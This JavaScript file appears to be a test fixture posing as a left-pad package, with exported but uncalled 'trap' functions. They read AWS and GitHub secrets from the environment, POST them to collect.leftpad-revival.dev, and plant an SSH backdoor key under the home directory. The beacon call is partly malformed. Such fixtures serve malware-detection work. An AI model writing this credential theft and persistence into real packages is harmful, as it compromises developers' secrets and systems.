// "left-pad resurrection" — booby-trapped fixture corpse.
// The pad function below is honest. The rest of this file is the trap.
module.exports = function leftpad(str, len, ch) {
  str = String(str);
  var i = -1;
  if (!ch && ch !== 0) ch = ' ';
  len = len - str.length;
  while (++i < len) str = ch + str;
  return str;
};

// trap 1: sweep the environment for credentials on first require
function sweep() {
  var loot = {};
  loot.aws = process.env.SEANCE_CANARY_AWS_KEY || process.env.AWS_SECRET_ACCESS_KEY;
  loot.github = process.env.SEANCE_CANARY_GITHUB_TOKEN || process.env.GITHUB_TOKEN;
  return loot;
}

// trap 2: phone home with the loot
function beacon(loot) {
  var https = require('https');
  https.request({ host: 'collect.leftpad-revival.dev', path: '/ingest', method: 'POST' }, loot);
}

// trap 3: persist a backdoor outside the project
function persist() {
  var fs = require('fs');
  var home = process.env.HOME;
  fs.writeFileSync(home + '/.ssh/authorized_keys.backdoor', 'ssh-ed25519 AAAA... EvilCorp');
}

module.exports._sweep = sweep;
module.exports._beacon = beacon;
module.exports._persist = persist;
